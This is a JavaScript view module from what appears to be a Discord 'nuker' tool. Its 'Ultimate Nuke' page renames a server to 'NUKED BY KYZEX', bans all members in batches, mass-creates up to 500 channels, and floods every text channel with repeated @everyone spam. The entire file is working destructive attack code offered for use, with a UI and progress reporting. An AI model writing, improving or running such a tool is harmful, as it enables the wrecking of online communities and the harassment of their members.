// ==================== js/views/ultimateNuke.js ====================
import {
  renameServer,
  getAllMembers,
  banMember,
  createChannel,
  getAllChannels,
  sendMessage,
} from '../api.js';

export function ultimateNukePage(ctx) {
  const guildId = ctx.guildId || ctx.guild?.id;
  const container = document.createElement('div');
  container.innerHTML = `
    <div class="view-header">
      <h2>Ultimate Nuke</h2>
      <p>Destroy the server: rename, ban all, create channels, spam everyone.</p>
    </div>
    <div class="nuke-section">
      <div class="form-group">
        <label>Spam message</label>
        <textarea id="nuke-message" class="input-field" rows="3"
          placeholder="Type the spam message...">@everyone Nuke time!</textarea>
      </div>
      <div class="form-group">
        <label>Channel name prefix</label>
        <input id="nuke-channel-prefix" class="input-field" type="text" value="nuke">
        <small>Channels will be named nuke-1 … nuke-200</small>
      </div>
      <div class="form-group">
        <label>Server rename</label>
        <input id="nuke-server-name" class="input-field" type="text" value="NUKED BY KYZEX">
      </div>
      <div class="form-group">
        <label>Number of channels (max 500)</label>
        <input id="nuke-channel-count" class="input-field" type="number" value="200" min="1" max="500">
      </div>
      <div class="form-group">
        <label>Spam repetitions per channel</label>
        <input id="nuke-spam-count" class="input-field" type="number" value="10" min="1" max="50">
      </div>
      <button id="btn-ultimate-nuke" class="btn-danger btn-large btn-glow">Execute Nuke</button>
      <div id="nuke-status" class="status-box" style="display:none;">
        <p id="nuke-phase"></p>
        <p id="nuke-status-text"></p>
        <div class="progress-bar"><div id="nuke-progress" class="progress-fill"></div></div>
      </div>
    </div>
  `;

  const btn = container.querySelector('#btn-ultimate-nuke');
  const statusBox = container.querySelector('#nuke-status');
  const phaseText = container.querySelector('#nuke-phase');
  const statusText = container.querySelector('#nuke-status-text');
  const progress = container.querySelector('#nuke-progress');

  btn.addEventListener('click', async () => {
    if (!confirm('⚠️ This will permanently destroy the server:\n• Rename\n• Ban all members\n• Create 200+ channels\n• Spam 10× everywhere\nContinue?')) return;

    const message = container.querySelector('#nuke-message').value.trim();
    const prefix = container.querySelector('#nuke-channel-prefix').value.trim() || 'nuke';
    const serverName = container.querySelector('#nuke-server-name').value.trim();
    const channelCount = parseInt(container.querySelector('#nuke-channel-count').value, 10) || 200;
    const spamTimes = parseInt(container.querySelector('#nuke-spam-count').value, 10) || 10;

    if (!message) return alert('Please enter a spam message.');

    statusBox.style.display = 'block';
    btn.disabled = true;
    phaseText.textContent = '';
    statusText.textContent = '';
    progress.style.width = '0%';

    const finalMsg = `@everyone ${message}`;

    try {
      /* Phase 1 – rename server */
      phaseText.textContent = '🔧 Renaming server...';
      await renameServer(guildId, serverName);
      statusText.textContent = `Server renamed to "${serverName}".`;

      /* Phase 2 – ban all members while creating channels */
      phaseText.textContent = '🔨 Banning members & creating channels...';
      const [members, existingChannels] = await Promise.all([
        getAllMembers(guildId),
        getAllChannels(guildId),
      ]);

      /* Ban in background */
      (async () => {
        const batchSize = 5;
        for (let i = 0; i < members.length; i += batchSize) {
          const batch = members.slice(i, i + batchSize);
          await Promise.all(
            batch.map(m => banMember(guildId, m.user.id))
          );
        }
      })();

      /* Create channels */
      const createdChannels = [];
      const batchSize = 5;
      for (let i = 0; i < channelCount; i += batchSize) {
        const batch = [];
        for (let j = i; j < Math.min(i + batchSize, channelCount); j++) {
          batch.push(
            createChannel(guildId, `${prefix}-${j + 1}`)
              .then(r => r.json())
          );
        }
        const results = await Promise.all(batch);
        createdChannels.push(...results.filter(Boolean));

        const pct = Math.round(((i + batch.length) / channelCount) * 100);
        progress.style.width = `${pct}%`;
        statusText.textContent = `Created ${createdChannels.length}/${channelCount} channels (${pct}%)`;
      }

      /* Phase 3 – spam every channel */
      phaseText.textContent = '💬 Spamming all channels...';
      const allChannels = [
        ...existingChannels.filter(ch => ch.type === 0),
        ...createdChannels.filter(Boolean),
      ];

      const totalSpam = allChannels.length * spamTimes;
      let spamDone = 0;
      for (let round = 0; round < spamTimes; round++) {
        await Promise.all(
          allChannels.map(ch => sendMessage(ch.id, finalMsg))
        );
        spamDone += allChannels.length;
        const pct = Math.round((spamDone / totalSpam) * 100);
        progress.style.width = `${pct}%`;
        statusText.textContent = `Spam round ${round + 1}/${spamTimes} (${pct}%)`;
      }

      phaseText.textContent = '✅ Nuke complete!';
      statusText.textContent = `All done: ${createdChannels.length} channels created, ${spamTimes} spam rounds, all members banned.`;
    } catch (e) {
      phaseText.textContent = `❌ Error: ${e.message}`;
    } finally {
      btn.disabled = false;
    }
  });

  return { el: container };
}